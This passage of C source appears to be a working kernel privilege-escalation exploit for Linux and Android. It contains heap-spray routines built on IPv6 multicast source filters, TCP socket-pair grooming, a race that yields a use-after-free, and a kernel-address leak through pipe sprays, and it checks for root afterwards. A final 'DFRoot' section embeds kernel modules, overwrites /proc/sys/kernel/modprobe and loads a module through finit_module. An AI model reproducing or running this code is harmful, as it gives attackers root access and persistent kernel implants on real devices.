		{ 0xff, 0x01, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x01 },
		{ 0xff, 0x3e, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0x12, 0x34 },
	};
	struct ipv6_mreq request;
	int index = full_lo_ifindex();
	size_t i;
	int saved = ENODEV;

	if (index <= 0)
		return ENODEV;
	if (g_spray_group_chosen) {
		memset(&request, 0, sizeof(request));
		memcpy(&request.ipv6mr_multiaddr, g_spray_group, 16U);
		request.ipv6mr_interface = (unsigned int)index;
		if (setsockopt(fd, IPPROTO_IPV6, IPV6_JOIN_GROUP,
			       &request, sizeof(request)) != 0)
			return errno;
		return 0;
	}
	for (i = 0; i < sizeof(groups) / sizeof(groups[0]); i++) {
		memset(&request, 0, sizeof(request));
		memcpy(&request.ipv6mr_multiaddr, groups[i], 16U);
		request.ipv6mr_interface = (unsigned int)index;
		if (setsockopt(fd, IPPROTO_IPV6, IPV6_JOIN_GROUP,
			       &request, sizeof(request)) == 0) {
			memcpy(g_spray_group, groups[i], 16U);
			g_spray_group_chosen = 1;
			return 0;
		}
		saved = errno;
	}
	return saved;
}

static int full_make_spray_socket(void)
{
	int fd;

	fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (full_join_multicast(fd) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	return fd;
}

static int full_create_spray_sockets(struct full_exploit_stage *stage)
{
	unsigned int i;

	for (i = 0; i < FULL_SPRAY_MAX; i++) {
		int fd = full_make_spray_socket();

		if (fd < 0)
			return -fd;
		stage->spray_fds[i] = fd;
		stage->spray_made++;
	}
	return 0;
}

static void full_build_filter_request(struct full_filter_req *request,
				      const struct full_spray_image *image)
{
	unsigned int i;

	memset(request, 0, sizeof(*request));
	request->interface_index = (uint32_t)full_lo_ifindex();
	request->fmode = MCAST_INCLUDE;
	request->numsrc = FULL_SPRAY_SOURCES;
	{
		struct sockaddr_in6 *group = (struct sockaddr_in6 *)&request->group;

		group->sin6_family = AF_INET6;
		memcpy(&group->sin6_addr, g_spray_group, 16U);
	}
	for (i = 0; i < FULL_SPRAY_SOURCES; i++) {
		struct sockaddr_in6 *source =
			(struct sockaddr_in6 *)&request->sources[i];

		source->sin6_family = AF_INET6;
		memcpy(&source->sin6_addr, image->obj + 24U + i * 16U, 16U);
	}
}

static int full_spray_filters(struct full_exploit_stage *stage,
			      uint64_t slide, unsigned int first,
			      unsigned int count, unsigned int *sent)
{
	struct full_spray_image image;
	struct full_filter_req request;
	unsigned int i;

	*sent = 0;
	if (first > FULL_SPRAY_MAX || count > FULL_SPRAY_MAX - first)
		return EINVAL;
	full_build_fake_message(&image, slide);
	full_build_filter_request(&request, &image);
	for (i = 0; i < count; i++) {
		int fd = stage->spray_fds[first + i];

		if (fd < 0)
			return EBADF;
		if (setsockopt(fd, IPPROTO_IPV6, MCAST_MSFILTER, &request,
			       sizeof(request)) != 0)
			return errno;
		(*sent)++;
	}
	return 0;
}

static int full_make_listener(struct full_exploit_stage *stage,
			      struct sockaddr_in *address)
{
	struct sockaddr_in local;
	socklen_t length = sizeof(local);
	int fd;
	int error_number;
	int one = 1;

	memset(&local, 0, sizeof(local));
	local.sin_family = AF_INET;
	local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return errno;
	stage->listener = fd;
	error_number = set_integer_option(fd, SOL_SOCKET, SO_REUSEADDR, one);
	if (error_number != 0)
		return error_number;
	if (bind(fd, (struct sockaddr *)&local, sizeof(local)) != 0)
		return errno;
	if (listen(fd, 64) != 0)
		return errno;
	if (getsockname(fd, (struct sockaddr *)&local, &length) != 0)
		return errno;
	*address = local;
	return 0;
}

static int full_establish_pair(struct full_exploit_stage *stage,
			       const struct sockaddr_in *address,
			       unsigned int index)
{
	struct full_socket_pair *pair = &stage->guards[index];
	int error_number;

	pair->tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (pair->tx < 0)
		return errno;
	error_number = set_integer_option(pair->tx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	if (connect(pair->tx, (const struct sockaddr *)address,
		    sizeof(*address)) != 0)
		return errno;
	pair->rx = accept4(stage->listener, NULL, NULL, SOCK_CLOEXEC);
	if (pair->rx < 0)
		return errno;
	error_number = set_integer_option(pair->rx, IPPROTO_TCP, TCP_NODELAY, 1);
	if (error_number != 0)
		return error_number;
	stage->pairs_made++;
	return 0;
}

static int full_wait_guards_held(struct full_socket_pair *guards,
				 unsigned int first, unsigned int end)
{
	uint64_t settled[FULL_GUARD_BITMAP_WORDS];
	uint64_t deadline_ns = deadline_after_ms(5000U);
	unsigned int remaining = end - first;
	unsigned int i;

	memset(settled, 0, sizeof(settled));
	while (remaining != 0U) {
		for (i = first; i < end; i++) {
			struct tcp_info information;
			socklen_t size = sizeof(information);
			unsigned int bit = i - first;
			uint64_t mask = UINT64_C(1) << (bit & 63U);
			int queued = 0;

			if ((settled[bit >> 6] & mask) != 0U)
				continue;
			memset(&information, 0, sizeof(information));
			if (ioctl(guards[i].rx, FIONREAD, &queued) != 0)
				return errno;
			if (getsockopt(guards[i].tx, IPPROTO_TCP, TCP_INFO,
				       &information, &size) != 0)
				return errno;
			if (queued == 1 && information.tcpi_unacked == 0U) {
				settled[bit >> 6] |= mask;
				remaining--;
			}
		}
		if (remaining == 0U)
			break;
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return ETIMEDOUT;
		sched_yield();
	}
	return 0;
}

static int full_arm_guards(struct full_socket_pair *guards,
			   unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = first; i < end; i++) {
		unsigned char byte = (unsigned char)i;

		error_number = send_once(guards[i].tx, &byte, sizeof(byte));
		if (error_number != 0)
			return error_number;
	}
	return full_wait_guards_held(guards, first, end);
}

static int full_drain_guard(struct full_socket_pair *pair)
{
	uint64_t deadline_ns = deadline_after_ms(2000U);
	unsigned char byte;

	for (;;) {
		ssize_t received = recv(pair->rx, &byte, sizeof(byte),
					MSG_DONTWAIT);

		if (received == 1)
			return 0;
		if (received < 0 && (errno == EINTR || errno == EAGAIN ||
				     errno == EWOULDBLOCK)) {
			if (interrupted != 0 || monotonic_ns() >= deadline_ns)
				return ETIMEDOUT;
			sched_yield();
			continue;
		}
		return received < 0 ? errno : ECONNRESET;
	}
}

static int full_drain_guards(struct full_socket_pair *guards,
			     unsigned int first, unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = first; i < end; i++) {
		error_number = full_drain_guard(&guards[i]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_drain_guards_reverse(struct full_socket_pair *guards,
				     unsigned int first,
				     unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = end; i > first; i--) {
		error_number = full_drain_guard(&guards[i - 1U]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_reclaim_reserved_guards(
	struct full_socket_pair *guards,
	const int reclaim_cpus[FULL_RECLAIM_CPU_COUNT])
{
	unsigned int i;
	int error_number;
	int sleep_result;

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int remote_first = end_guard -
			FULL_REMOTE_KICK_GUARDS_PER_CPU;
		unsigned int donor_index =
			(i + 1U) % FULL_RECLAIM_CPU_COUNT;

		error_number = pin_current_thread(reclaim_cpus[donor_index]);
		if (error_number != 0)
			return error_number;
		error_number = full_drain_guards_reverse(guards, remote_first,
							 end_guard);
		if (error_number != 0)
			return error_number;
	}
	do {
		sleep_result = usleep(FULL_DEFER_SETTLE_US);
	} while (sleep_result != 0 && errno == EINTR && !stopping());
	if (sleep_result != 0)
		return errno != 0 ? errno : EIO;

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_LOCAL_TAIL_GUARDS_PER_CPU;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			return error_number;
		error_number = full_drain_guards_reverse(guards, first_guard,
							 end_guard);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static void full_cleanup_safe_leak_gate_miss(struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	int thread_error;

	atomic_store_explicit(&stage->aux_argument.phase, -1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("safe leak-miss aux join failed", false);
	stage->aux_joined = true;
	if (stage->aux.tx >= 0) {
		(void)close(stage->aux.tx);
		stage->aux.tx = -1;
		closed++;
	}
	if (stage->aux.rx >= 0) {
		(void)close(stage->aux.rx);
		stage->aux.rx = -1;
		closed++;
	}
}

static void full_cleanup_safe_final_gate_miss(
	struct full_exploit_stage *stage,
	int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
	bool prime_only)
{
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = {
		q_cpu, v_cpu, morph_cpu, old_cpu
	};
	unsigned int guards_drained = 0;
	unsigned int guard_fds_closed = 0;
	unsigned int spray_closed = 0;
	unsigned int i;
	int error_number;

	if (stage->pre_armed) {
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-drain CPU migration failed",
				false);
		error_number = full_drain_guards(stage->guards, 0U,
						 FULL_FIRST_DRAIN_COUNT);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-guard drain failed", false);
		guards_drained += FULL_FIRST_DRAIN_COUNT;
		error_number = full_reclaim_reserved_guards(stage->guards,
							    reclaim_cpus);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss reserved-guard reclaim failed", false);
		guards_drained += FULL_RECLAIM_CPU_COUNT *
			FULL_RECLAIM_GUARDS_PER_CPU;
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss close CPU migration failed", false);
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0 &&
		    setsockopt(stage->guards[i].tx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard tx linger failed",
					    false);
		if (stage->guards[i].rx >= 0 &&
		    setsockopt(stage->guards[i].rx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard rx linger failed",
					    false);
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0) {
			(void)close(stage->guards[i].tx);
			stage->guards[i].tx = -1;
			guard_fds_closed++;
		}
		if (stage->guards[i].rx >= 0) {
			(void)close(stage->guards[i].rx);
			stage->guards[i].rx = -1;
			guard_fds_closed++;
		}
	}
	if (stage->listener >= 0) {
		(void)close(stage->listener);
		stage->listener = -1;
		guard_fds_closed++;
	}
	for (i = 0; i < stage->spray_made; i++) {
		if (stage->spray_fds[i] >= 0) {
			(void)close(stage->spray_fds[i]);
			stage->spray_fds[i] = -1;
			spray_closed++;
		}
	}
	(void)spray_closed;
	free(stage->guards);
	stage->guards = NULL;
	if (prime_only) {
	} else {
	}
}

static bool full_run_leak_stage(struct full_leak_stage *stage,
				unsigned int stage_index,
				const struct distinct_config *base_config,
				const struct sock_filter *filter,
				int old_cpu, int morph_cpu, int v_cpu,
				int q_cpu,
				uint64_t *validated_slide)
{
	struct distinct_config config = *base_config;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	uint64_t candidate = 0;
	unsigned int aux_ooo = 0;
	unsigned int fd_budget;
	unsigned int unacked = UINT_MAX;
	unsigned int i;
	int queued = 0;
	int error_number;
	int thread_error;

	full_init_leak_stage(stage);
	stage->aux_argument.cpu = q_cpu;
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.delay_us = full_leak_delay_us[stage_index];
	config.port_offset = full_stage_port_offset(false, stage_index);

	error_number = make_aux_pair(filter, &stage->aux);
	if (error_number != 0)
		distinct_quarantine("leak aux pair allocation failed", false);
	thread_error = pthread_create(&stage->aux_thread, NULL,
				      full_leak_aux_thread,
				      &stage->aux_argument);
	if (thread_error != 0)
		distinct_quarantine("leak aux thread allocation failed", false);
	stage->aux_started = true;
	if (!distinct_wait_nonzero(&stage->aux_argument.ready,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak aux L preparation failed", false);
	if (ioctl(stage->aux.rx, FIONREAD, &queued) != 0 || queued != 0)
		distinct_quarantine("leak aux L filter state ambiguous", false);

	error_number = distinct_run_dual_race(&config, filter, old_cpu,
					      morph_cpu, v_cpu, q_cpu,
					      &stage->race);
	if (error_number != 0) {
		full_cleanup_safe_leak_gate_miss(stage);
		if (stopping())
			distinct_quarantine("deadline during leak gate", false);
		return false;
	}
	if (!stage->race.hazardous)
		distinct_quarantine("leak gate returned without hazardous root",
				    false);
	stage->gate = true;

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	if (setsockopt(stage->race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0)
		distinct_quarantine("leak Q linger setup failed", false);
	if (close(stage->race.q_fd) != 0) {
		stage->race.q_fd = -1;
		distinct_quarantine("leak Q close failed", false);
	}
	stage->race.q_fd = -1;
	atomic_store_explicit(&stage->aux_argument.phase, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	(void)sched_yield();
	if (!distinct_wait_nonzero(&stage->aux_argument.b_done,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak B reclaim failed", false);
	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("leak natural stale purge failed", false);
	fd_budget = pipe_budget_from_rlimit();
	if (fd_budget < FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("leak pipe fd budget insufficient", false);
	stage->pipes = calloc(FULL_LEAK_PIPE_COUNT, sizeof(*stage->pipes));
	if (stage->pipes == NULL)
		distinct_quarantine("leak pipe descriptor allocation failed", false);
	for (i = 0; i < FULL_LEAK_PIPE_COUNT; i++) {
		stage->pipes[i][0] = -1;
		stage->pipes[i][1] = -1;
	}
	stage->pipes_made = create_pipes(stage->pipes,
					 FULL_LEAK_PIPE_COUNT);
	if (stage->pipes_made != FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("default pipe precreation failed", false);

	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("leak aux join failed", false);
	stage->aux_joined = true;

	error_number = read_ooo_packets(stage->aux.rx, &aux_ooo);

	error_number = detach_filter(stage->aux.rx);
	if (error_number != 0)
		distinct_quarantine("leak filter detach failed", false);
	error_number = wait_for_queued_bytes(
		stage->aux.rx, (int)(FULL_LEAK_LOST_SIZE + OOO_LEN),
		deadline_after_ms(RETRANSMIT_TIMEOUT_MS), &queued);
	if (error_number != 0)
		distinct_quarantine("leak retransmit failed", false);
	error_number = set_integer_option(stage->aux.rx, IPPROTO_IP,
					  IP_MINTTL, 200);
	if (error_number != 0)
		distinct_quarantine("leak reset shield failed", false);
	error_number = consume_exact(stage->aux.rx, FULL_LEAK_LOST_SIZE);
	if (error_number != 0)
		distinct_quarantine("leak L consume failed", false);
	error_number = wait_for_all_acked(stage->aux.tx,
					  deadline_after_ms(BARRIER_TIMEOUT_MS),
					  &unacked);
	if (error_number != 0)
		distinct_quarantine("leak cumulative ACK failed", false);

	stage->pipes_resized = full_resize_leak_pipes(stage->pipes,
						      stage->pipes_made);
	if (stage->pipes_resized != stage->pipes_made)
		distinct_quarantine("128KiB pipe ring resize failed", false);
	stage->pipes_filled = fill_pipes(stage->pipes, stage->pipes_made);
	if (stage->pipes_filled != stage->pipes_made)
		distinct_quarantine("leak pipe spray allocation failed", false);

	error_number = full_scan_leak_payload(stage->aux.rx, &candidate);
	if (error_number != 0) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("failed leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("failed leak pipe close incomplete",
					    false);
		return false;
	}
	if (!distinct_validate_slide(candidate, validated_slide)) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("invalid leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("invalid leak pipe close incomplete",
					    false);
		return false;
	}
	stage->pipes_retired = full_retire_failed_leak_pipes(
		stage->pipes, stage->pipes_made);
	if (stage->pipes_retired != stage->pipes_made)
		distinct_quarantine("valid leak ring retirement incomplete",
				    false);
	{
		unsigned int retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);

		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("valid leak pipe close incomplete",
					    false);
	}
	stage->candidate_valid = true;
	return true;
}

static bool full_run_exploit_stage(struct full_exploit_stage *stage,
				   unsigned int stage_index,
				   bool prime_only,
				   const struct distinct_config *base_config,
				   const struct sock_filter *filter,
				   int old_cpu, int morph_cpu, int v_cpu,
				   int q_cpu, uint64_t slide)
{
	struct distinct_config config = *base_config;
	struct sockaddr_in address;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = {
		q_cpu, v_cpu, morph_cpu, old_cpu
	};
	unsigned int messages = 0;
	unsigned int i;
	int error_number;

	full_init_exploit_stage(stage);
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.port_offset = full_stage_port_offset(true, stage_index);
	stage->guards = calloc(FULL_GUARD_COUNT, sizeof(*stage->guards));
	if (stage->guards == NULL)
		distinct_quarantine("guard descriptor allocation failed", false);
	for (i = 0; i < FULL_GUARD_COUNT; i++) {
		stage->guards[i].tx = -1;
		stage->guards[i].rx = -1;
	}

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("guard CPU migration failed", false);
	error_number = full_create_spray_sockets(stage);
	if (error_number != 0)
		distinct_quarantine("spray socket allocation failed", false);
	error_number = full_make_listener(stage, &address);
	if (error_number != 0)
		distinct_quarantine("guard listener allocation failed", false);
	for (i = 0; i < FULL_GUARD_COUNT; i++) {
		error_number = full_establish_pair(stage, &address, i);
		if (error_number != 0)
			distinct_quarantine("guard pair allocation failed", false);
	}

	error_number = full_arm_guards(stage->guards, 0U,
				       FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("Q prime-guard arm failed", false);
	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_RECLAIM_GUARDS_PER_CPU;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			distinct_quarantine("reserved guard-arm CPU migration failed",
					    false);
		error_number = full_arm_guards(stage->guards, first_guard,
					       end_guard);
		if (error_number != 0)
			distinct_quarantine("reserved guard arm failed", false);
	}
	stage->pre_armed = true;
	if (prime_only) {
		full_cleanup_safe_final_gate_miss(stage, old_cpu,
						  morph_cpu, v_cpu, q_cpu,
						  true);
		return false;
	}

	error_number = distinct_run_dual_race(&config, filter, old_cpu,
					      morph_cpu, v_cpu, q_cpu,
					      &stage->race);
	if (error_number != 0) {
		full_cleanup_safe_final_gate_miss(stage, old_cpu,
					  morph_cpu, v_cpu, q_cpu, false);
		if (stopping())
			distinct_quarantine("deadline during final gate", false);
		return false;
	}
	if (!stage->race.hazardous)
		distinct_quarantine("final gate returned without hazardous root",
				    false);
	stage->gate = true;

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("post-guard CPU migration failed", false);
	error_number = full_arm_guards(stage->guards,
				       FULL_PRE_GUARD_COUNT,
				       FULL_GUARD_COUNT);
	if (error_number != 0)
		distinct_quarantine("post-guard arm failed", false);
	stage->post_armed = true;

	error_number = full_drain_guards(stage->guards, 0U,
					 FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("first 448 guard drain failed", false);

	if (setsockopt(stage->race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0)
		distinct_quarantine("final Q linger setup failed", false);
	if (close(stage->race.q_fd) != 0) {
		stage->race.q_fd = -1;
		distinct_quarantine("final Q close failed", false);
	}
	stage->race.q_fd = -1;
	stage->q_freed = true;

	error_number = full_drain_guards_reverse(stage->guards,
						 FULL_PRE_GUARD_COUNT,
						 FULL_GUARD_COUNT);
	if (error_number != 0)
		distinct_quarantine("Q bulk guard drain failed", false);

	error_number = full_reclaim_reserved_guards(stage->guards,
						    reclaim_cpus);
	if (error_number != 0)
		distinct_quarantine("reserved guard reclaim failed", false);
	stage->guards_drained = true;

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_socket = i * FULL_SPRAY_PER_CPU;
		unsigned int batch_sprayed = 0;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			distinct_quarantine("spray CPU migration failed", false);
		error_number = full_spray_filters(stage, slide, first_socket,
						 FULL_SPRAY_PER_CPU,
						 &batch_sprayed);
		if (error_number != 0)
			distinct_quarantine("fake source-filter batch spray failed", false);
		messages += batch_sprayed;
	}
	stage->sprayed = true;

	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("final natural V stale purge failed", false);
	stage->stale_purged = true;
	if (getuid() == 0 && geteuid() == 0)
		return true;
	distinct_quarantine("UID miss after stale purge; allocator tainted",
			    false);
}


/*
 * DFRoot UAR backend tail: Android 6.6 port glue.
 * Replaces the Ubuntu proof/shell handoff with a DFRoot LKM handoff.
 */

#define DFROOT_DIR "/data/user_de/0/df.root"
#define DFROOT_KO DFROOT_DIR "/uar.ko"
#define DFROOT_SCRIPT DFROOT_DIR "/uar.sh"
#define DFROOT_TRIGGER DFROOT_DIR "/uar.trigger"

struct uar_ko_image {
	int android_release;
	int major;
	int minor;
	const char *start;
	const char *end;
};

__asm__(
	".section .rodata\n"
	".global uar_ko_15_6_6_start\n.global uar_ko_15_6_6_end\n"
	"uar_ko_15_6_6_start:\n.incbin \"ko/dfroot-android15-6.6.ko\"\nuar_ko_15_6_6_end:\n"
	".global uar_ko_14_6_1_start\n.global uar_ko_14_6_1_end\n"
	"uar_ko_14_6_1_start:\n.incbin \"ko/dfroot-android14-6.1.ko\"\nuar_ko_14_6_1_end:\n"
	".global uar_ko_14_5_15_start\n.global uar_ko_14_5_15_end\n"
	"uar_ko_14_5_15_start:\n.incbin \"ko/dfroot-android14-5.15.ko\"\nuar_ko_14_5_15_end:\n"
	".global uar_ko_15_5_15_start\n.global uar_ko_15_5_15_end\n"
	"uar_ko_15_5_15_start:\n.incbin \"ko/dfroot-android13-5.15.ko\"\nuar_ko_15_5_15_end:\n"
	".global uar_ko_16_6_12_start\n.global uar_ko_16_6_12_end\n"
	"uar_ko_16_6_12_start:\n.incbin \"ko/dfroot-android16-6.12.ko\"\nuar_ko_16_6_12_end:\n"
	".global uar_ko_17_6_18_start\n.global uar_ko_17_6_18_end\n"
	"uar_ko_17_6_18_start:\n.incbin \"ko/dfroot-android17-6.18.ko\"\nuar_ko_17_6_18_end:\n"
);

extern char uar_ko_15_6_6_start[], uar_ko_15_6_6_end[];
extern char uar_ko_14_6_1_start[], uar_ko_14_6_1_end[];
extern char uar_ko_14_5_15_start[], uar_ko_14_5_15_end[];
extern char uar_ko_15_5_15_start[], uar_ko_15_5_15_end[];
extern char uar_ko_16_6_12_start[], uar_ko_16_6_12_end[];
extern char uar_ko_17_6_18_start[], uar_ko_17_6_18_end[];

static const struct uar_ko_image uar_ko_images[] = {
	{15, 6, 6, uar_ko_15_6_6_start, uar_ko_15_6_6_end},
	{14, 6, 1, uar_ko_14_6_1_start, uar_ko_14_6_1_end},
	{14, 5, 15, uar_ko_14_5_15_start, uar_ko_14_5_15_end},
	{13, 5, 15, uar_ko_15_5_15_start, uar_ko_15_5_15_end},
	{16, 6, 12, uar_ko_16_6_12_start, uar_ko_16_6_12_end},
	{17, 6, 18, uar_ko_17_6_18_start, uar_ko_17_6_18_end},
};

static int uar_write_all(int fd, const void *data, size_t length)
{
	const unsigned char *p = data;

	while (length != 0U) {
		ssize_t written = write(fd, p, length);

		if (written < 0 && errno == EINTR)
			continue;
		if (written <= 0)
			return written < 0 ? errno : EIO;
		p += written;
		length -= (size_t)written;
	}
	return 0;
}

static int uar_write_file(const char *path, const void *data, size_t length,
			  mode_t mode)
{
	int fd;
	int error_number;

	unlink(path);
	fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
	if (fd < 0)
		return errno;
	error_number = uar_write_all(fd, data, length);
	if (close(fd) != 0 && error_number == 0)
		error_number = errno;
	if (error_number == 0)
		(void)chmod(path, mode);
	return error_number;
}

static int uar_check_kernel(void)
{
	struct utsname u;
	size_t i;

	if (uname(&u) != 0)
		return errno;
	for (i = 0; i < sizeof(uar_kernel_profiles) /
				sizeof(uar_kernel_profiles[0]); i++) {
		if (strstr(u.release, uar_kernel_profiles[i].release) != NULL) {
			g_uar_profile = &uar_kernel_profiles[i];
			printf("UAR: kernel profile %s\n",
			       g_uar_profile->release);
			return 0;
		}
	}
	if (getenv("UAR_FORCE") != NULL) {
		fprintf(stderr, "UAR: warning: forcing unsupported kernel %s\n",
			u.release);
		g_uar_profile = &uar_kernel_profiles[0];
		return 0;
	}
	fprintf(stderr,
		"UAR: unsupported kernel %s (profiles: NX789J 6.6.56 / 6.6.92); refusing to run\n",
		u.release);
	return ENOTSUP;
}

static const struct uar_ko_image *uar_select_ko(void)
{
	struct utsname u;
	int android_release = 15;
	int major = 6;
	int minor = 6;
	const char *marker;
	size_t i;

	if (uname(&u) == 0) {
		(void)sscanf(u.release, "%d.%d", &major, &minor);
		marker = strstr(u.release, "android");
		if (marker != NULL)
			android_release = atoi(marker + 7);
	}
	for (i = 0; i < sizeof(uar_ko_images) / sizeof(uar_ko_images[0]); i++) {
		if (uar_ko_images[i].major != major ||
		    uar_ko_images[i].minor != minor)
			continue;
		if (uar_ko_images[i].android_release == android_release)
			return &uar_ko_images[i];
	}
	for (i = 0; i < sizeof(uar_ko_images) / sizeof(uar_ko_images[0]); i++)
		if (uar_ko_images[i].major == major &&
		    uar_ko_images[i].minor == minor)
			return &uar_ko_images[i];
	return NULL;
}

#define UAR_TMP_KO "/data/local/tmp/uar.ko"
#define UAR_TMP_SCRIPT "/data/local/tmp/uar.sh"

static int uar_stage_ko_at(const char *path)
{
	const struct uar_ko_image *image = uar_select_ko();
	int error_number;

	if (image == NULL)
		return ENOTSUP;
	error_number = uar_write_file(path, image->start,
				      (size_t)(image->end - image->start), 0644);
	if (error_number != 0)
		return error_number;
	printf("UAR: staged %s (android%d-%d.%d)\n", path,
	       image->android_release, image->major, image->minor);
	return 0;
}

static int uar_stage_script_at(const char *path, const char *ko_path)
{
	char script[512];
	int length;
	int error_number;

	length = snprintf(script, sizeof(script),
			  "#!/system/bin/sh\n"
			  "PATH=/system/bin:/vendor/bin\n"
			  "insmod %s 2>/dev/null || "
			  "/vendor/bin/insmod %s 2>/dev/null\n",
			  ko_path, ko_path);
	if (length <= 0 || (size_t)length >= sizeof(script))
		return ENAMETOOLONG;
	error_number = uar_write_file(path, script, (size_t)length, 0755);
	if (error_number == 0)
		printf("UAR: staged %s\n", path);
	return error_number;
}

static int uar_write_modprobe_path(const char *path)
{
	int fd;
	int error_number;

	fd = open("/proc/sys/kernel/modprobe", O_WRONLY | O_CLOEXEC);
	if (fd < 0)
		return errno;
	error_number = uar_write_all(fd, path, strlen(path));
	if (close(fd) != 0 && error_number == 0)
		error_number = errno;
	return error_number;
}

static int uar_try_finit_module_at(const char *path)
{
	int fd;
	int result;

	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return errno;
	result = (int)syscall(SYS_finit_module, fd, "", 0);
	if (result != 0)
		result = errno;
	else
		result = 0;
	close(fd);
	return result;
}

static void uar_trigger_module(void)
{
	static const unsigned char magic[4] = { 0, 0, 0, 0 };
